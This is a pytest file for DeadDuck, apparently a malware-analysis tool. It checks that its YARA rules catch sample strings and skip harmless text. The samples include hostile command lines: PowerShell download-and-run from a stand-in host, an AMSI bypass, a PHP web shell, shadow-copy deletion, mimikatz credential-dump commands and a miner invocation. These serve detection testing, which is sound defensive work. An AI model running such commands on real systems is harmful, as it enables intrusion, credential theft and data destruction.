"""The YARA plugin and DeadDuck's own rules. Needs Docker.

Each example holds only the words a rule looks for. None of them does anything when run.
"""

import base64
from dataclasses import replace
from io import BytesIO
from pathlib import Path

import pytest

from deadduck.core.analyse import Analysis
from deadduck.core.model import Origin
from deadduck.core.worker import Runner
from deadduck.core.yara_draft import Drafter

from .conftest import Workshop

pytestmark = pytest.mark.isolation
# In two parts, so that antivirus software does not take this file for the test file.
EICAR = rb"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-" + b"ANTIVIRUS-TEST-FILE!$H+H*"
ENCODED = base64.b64encode("Write-Output 'hello from a test'".encode("utf-16-le"))

EXAMPLES = {
    "powershell_encoded_command": b"powershell.exe -NoP -enc " + ENCODED,
    "powershell_download_and_run": b"IEX (New-Object Net.WebClient).DownloadString('http://a.test')",
    "powershell_hidden_window": b"powershell -w hidden -ep bypass -file a.ps1",
    "amsi_bypass": b"GetField('amsiInitFailed').SetValue($null,$true)",
    "memory_loaded_dotnet": b"[Reflection.Assembly]::Load([Convert]::FromBase64String($a))",
    "script_drops_and_runs": b"'MSXML2.XMLHTTP' 'ADODB.Stream' 'WScript.Shell'",
    "built_in_tool_downloads": b"certutil -urlcache -f http://a.test/b c",
    "starts_with_windows": rb"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v a",
    "php_web_shell": b"<?php system($_GET['c']); ?>",
    "eicar_test_file": EICAR,
    "deletes_backups": b"vssadmin.exe delete shadows /all",
    "ransom_note": b"All your files have been encrypted! Pay in bitcoin.",
    "password_theft_tool": b"sekurlsa::logonpasswords lsadump::dcsync",
    "browser_password_theft": rb"\Google\Chrome\User Data \Microsoft\Edge\User Data password_value",
    "crypto_miner": b"xmrig -o stratum+tcp://pool.test:3333",
    "sends_data_through_chat_service": b"https://api.telegram.org/bot123456789:" + b"A" * 35,
    "reflective_loader": b"_ReflectiveLoader@4",
    "cobalt_strike_beacon": rb"beacon.x64.dll beacon.dll %s as %s\%s: %d",
    "looks_for_analysis_tools": b"wireshark procmon x64dbg vboxservice",
}
HARMLESS = [
    b"This page explains how powershell -File backup.ps1 is used every night.",
    b"Wireshark is a tool for looking at network traffic.",
    b"To restore, open the list of shadow copies with vssadmin list shadows.",
    b"The encrypted files were sent to the bank by courier.",
    b"function load() { return fetch('https://example.com/data.json'); }",
]


def rules(analysis: Analysis) -> set[str]:
    return {
        finding.claim.rpartition("[deadduck-core/")[2].rstrip("]")
        for finding in analysis.run.findings
    }


def test_plugin_keeps_the_contract(workshop: Workshop) -> None:
    sample = b"rem a\r\n" + EXAMPLES["deletes_backups"] + b"\r\n"
    analysis = workshop.check("yara", sample, "script/batch")
    assert analysis.run.facts["bundles"] == {"deadduck-core": "1.0.0"}
    [finding] = analysis.run.findings
    assert (finding.origin, finding.attack) == (Origin.RULE, ("T1490",))
    [evidence] = finding.evidence
    assert sample[evidence.start :][: evidence.length or 0] == b"vssadmin.exe delete shadows"


def test_every_rule_finds_its_example(workshop: Workshop) -> None:
    found = {
        name: rules(workshop.run("yara", text, "text/plain")) for name, text in EXAMPLES.items()
    }
    assert {name for name in EXAMPLES if name not in found[name]} == set()


def test_ordinary_text_matches_nothing(workshop: Workshop) -> None:
    assert rules(workshop.run("yara", b"\n".join(HARMLESS), "text/plain")) == set()


def test_drafts_a_rule_that_fits_only_the_file(workshop: Workshop, tmp_path: Path) -> None:
    texts = [f"C:\\build\\part{letter * 3}\\loader.pdb".encode() for letter in "abcde"]
    sample = b"MZ\0" + b"\0".join(
        [*texts, "http://bad.test/gate".encode("utf-16-le"), b"import json"]
    )
    (tmp_path / "harmless.exe").write_bytes(b"MZ\0" + texts[2])
    (tmp_path / "large").write_bytes(bytes(30_000_000))
    file = replace(workshop.store.add(BytesIO(sample), len(sample)), type="windows/exe")
    runner = Runner()
    drafter = Drafter(
        runner, workshop.store, runner.image_id(workshop.manifest("yara").image), print
    )
    made = drafter.draft(file, [tmp_path])
    assert (len(made.texts), made.dropped) == (5, 1)
    assert "http://bad.test/gate" in made.rule
    assert (made.trial.matched, made.trial.skipped) == (0, 0)
    own = drafter.draft(file).trial  # the image holds a few Windows programs too, from pip
    assert own.files > 1000
    assert made.trial.files - own.files == 2
    assert made.trial.same_kind - own.same_kind == 1
